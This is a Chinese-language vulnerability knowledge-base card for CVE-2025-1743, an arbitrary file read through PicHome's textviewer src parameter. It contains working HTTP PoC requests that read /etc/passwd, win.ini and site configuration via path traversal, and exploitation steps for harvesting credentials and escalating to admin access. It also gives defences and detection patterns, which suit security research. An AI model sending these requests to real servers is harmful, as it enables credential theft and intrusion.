---
id: web-php-pichome-textviewer-src-file-get-contents-arbitrary-read
title: PicHome textviewer 模块 src 参数直接 urldecode 后进 file_get_contents：任意路径文件读取（CVE-2025-1743）
type: scenario
domain: web
path: web/php
technique: pichome-textviewer-src-file-get-contents-arbitrary-read
tags:
- php
- file-read
- path-traversal
- pichome
- cve-2025-1743
- file_get_contents
cve:
- CVE-2025-1743
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
affected_versions: 2.1.0
verification:
  verified_by: verifier-V1032
  verified_at: '2026-12-10T07:46:47+08:00'
  notes: 已对照原文与图01/02核对：VBase 定义 MOD=mod、OP=op 路由，textviewer/index.php 中 if($_GET[src]){ $str = file_get_contents(urldecode($_GET[src])); } 与卡片逐字一致；进入该分支前仅有 !isset($_GET[src]) && !$rid 的 Access Denied 判定，代码片段未见登录/角色校验，与卡描述相符；CVE-2025-1743 原文记录为 zyx0814 Pichome 2.1.0 的 /index.php?mod=textviewer src 路径穿越，affected_versions 2.1.0 与原文明确版本一致。dedup 除自匹配外无 duplicate，均为 new/related（file_get_contents 穿越读类卡）非同链。未验证点：原文未给出实际读取 /etc/passwd 的响应截图，任意读未端到端回显；未对目标实测。无 sources/source_url。
url: /docs/web/php/web-php-pichome-textviewer-src-file-get-contents-arbitrary-read/
draft: false
kb_aliases:
- CVE-2025-1743
- PicHome 任意文件读取
- textviewer src 路径穿越
- index.php?mod=textviewer&op=index&src=
- file_get_contents 未过滤路径
---

## 一句话结论

PicHome 的路由 `index.php?mod=textviewer&op=index` 进入 `dzz/textviewer/index.php` 后，把请求参数 `src` 只做一次 `urldecode` 就直接交给 `file_get_contents()`，没有白名单、`realpath` 校验或目录约束；攻击者传绝对路径或 `../` 穿越路径即可读取 Web 进程有权访问的任意文件（CVE-2025-1743，影响 2.1.0）。

## 原理

- PicHome 的入口 `index.php` 按 `mod`（模块/目录）、`op`（操作/函数）分发，最终 `require` 到 `dzz/textviewer/index.php`；该文件判断 `$_GET['src']` 存在即执行 `$str = file_get_contents(urldecode($_GET['src']));`，把用户输入原样当作文件路径。
- `file_get_contents()` 接受本地绝对路径与含 `../` 的相对路径，且不受"只能读上传目录"之类业务限制；代码没有 `basename()`、`realpath()` 前缀校验、后缀白名单或 `open_basedir` 收紧，因此路径穿越直接成立。
- 由于先 `urldecode`，URL 中的 `%2F`、`%2E%2E` 等编码在进入函数前会被还原，可绕过只看原始 query 字符的简单规则；读取结果由 textviewer 功能输出（原文代码片段未见登录/角色校验，模块入口可直接访问）。
- 可读范围取决于 Web 进程权限：Linux 下可读 `/etc/passwd`、站点配置与数据库口令文件；Windows 下可读 `C:\Windows\win.ini`、程序配置与日志，为后续登录后台或横向提供凭据。

## 触发条件

- PicHome 2.1.0（CVE-2025-1743 标注版本）且 textviewer 模块启用、路由可访问；
- 目标 Web 进程对想读取的文件有读权限（Web 目录、配置、系统公开文件必然满足）；
- 入口未对该模块做额外鉴权（原文代码片段无登录校验，CVE 记录为可远程利用）。

## 利用步骤

1. 确认路由可达：访问 `/index.php?mod=textviewer&op=index`，观察是否进入 textviewer 功能而非登录页。
2. 传绝对路径读取系统文件：`/index.php?mod=textviewer&op=index&src=/etc/passwd`（Windows：`src=C:/Windows/win.ini`）。
3. 用 `../` 逐步回退读站点敏感文件（配置文件、`data/` 下的缓存与数据库配置、日志），必要时对路径做 URL 编码（函数会先 `urldecode`）。
4. 从配置拿到数据库/管理员凭据或 session 材料，登录后台继续利用（上传、模板等）。

## PoC

```http
GET /index.php?mod=textviewer&op=index&src=/etc/passwd HTTP/1.1
Host: target

# Windows 目标
GET /index.php?mod=textviewer&op=index&src=C:/Windows/win.ini HTTP/1.1

# 穿越读取站点配置（按实际目录层级调整）
GET /index.php?mod=textviewer&op=index&src=../../data/config/config.php HTTP/1.1
```

```text
利用 URL（原文）:
/index.php?mod=textviewer&op=index&src=the_file_path_you_want_to_check
```

## 变体与关联

- 同产品另一条链：PicHome 头像上传仅校验客户端 MIME 导致上传 `.php` 直接执行（CVE-2024-24393，见同批上传卡），文件读取可用于先拿配置凭据再进后台触发上传。
- 通用变体：`file_get_contents`/`readfile`/`fopen` 直接拼接用户参数；`urldecode` 先于校验执行时，用 `%2e%2e%2f` 绕过字符黑名单。
- 与本卡相近的 PHP 文件读取卡（如 ThinkPHP 导入参数穿越读）区别在于入口与参数名不同，原理同为未规范化路径直入文件函数。

## 检测与防御

- 防御：对读取路径做白名单目录 + `realpath()` 前缀校验，拒绝绝对路径与 `..`；只允许读取指定根目录下的资源；收紧 `open_basedir`；textviewer 等模块加登录与权限校验。
- 检测：请求 `mod=textviewer` 且 `src` 含 `/etc/`、`win.ini`、`..`、`%2e%2e` 等特征的访问；同一来源随后访问配置/登录接口的异常序列。
